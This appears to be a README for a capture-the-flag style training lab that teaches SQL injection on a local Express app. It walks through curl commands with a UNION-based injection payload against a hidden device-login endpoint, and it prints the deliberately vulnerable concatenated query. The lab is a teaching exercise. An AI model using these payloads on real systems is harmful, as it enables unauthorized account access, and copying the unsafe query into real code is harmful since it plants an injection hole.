# SQLi Login Bypass — Hard

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express / sql.js
**Difficulty:** Hard — the obvious endpoint is fixed; the bug has moved

## Objective

Reach the admin dashboard. The main `/login` form is now safe — properly parameterized, no injection possible there. Somewhere else in this app is a different, unsanitized entry point. Find it first, then exploit it.

Flag: `FLAG{sqli_login_bypass_hard_ok}`

## How to Run

```bash
chmod +x run.sh
PORT=8003 ./run.sh
```

Visit: `http://localhost:8003/login`

## Tools to Use

- **Burp Suite** — Proxy to capture all traffic while you interact with the page normally, then check history for any requests you didn't expect. Also check the page source / DOM for hidden elements Burp's proxy history won't show you directly.
- **curl** — for scripting once you've identified the endpoint and injection point
- View-source (Ctrl+U) — sometimes the fastest recon tool of all

## Hints

1. Confirm the main login really is safe — try your medium-tier payload against it. It should fail cleanly, not error out.
2. This app has a second feature beyond the visible login form. Look at the full page source, not just what's rendered.
3. There's a hidden form on the login page. What does it submit, and to where?
4. That hidden endpoint takes a numeric ID and puts it straight into a query — no quotes involved, so quote-based filters (even if there were any) wouldn't matter here.
5. You don't know the admin's row ID. You'll need an injection technique that doesn't require guessing it.

## Curl Hints

```bash
# Confirm main login is safe:
curl -i -X POST http://localhost:8003/login -d "username=admin'--&password=x"

# Found the hidden endpoint (device-login) and its parameter (device_id) —
# try the "obvious" value first:
curl -i -c cookies.txt -X POST http://localhost:8003/device-login -d "device_id=1"
curl -b cookies.txt http://localhost:8003/dashboard
# (this logs in as SOME user — check the role. If it's not admin, you need
#  a technique that doesn't depend on knowing the right ID)

# UNION-based approach — pull the admin row directly by role instead of guessing an ID:
curl -i -c cookies2.txt -X POST http://localhost:8003/device-login \
  --data-urlencode "device_id=0 UNION SELECT id,username,password,role FROM users WHERE role='admin'"
curl -b cookies2.txt http://localhost:8003/dashboard
```

## What's Actually Happening (read after solving)

`/login` uses a real parameterized query — genuinely safe. But the page also ships a hidden "device quick-login" form (a `<input type="hidden" name="device_id" value="1">`, visible only in page source) that posts to `/device-login`, where the ID is concatenated directly into the query with no quoting at all:

```js
const query = `SELECT * FROM users WHERE id = ${device_id}`;
```

Because it's a numeric context, there are no quotes to escape or filter — `UNION SELECT` just needs a matching column count, which you get from watching the app's normal responses. This mirrors a very common real-world pattern: a team fixes the reported/obvious bug, but a secondary or "internal-only" feature that reuses similarly unsafe query-building slips through review because nobody thought to test it.
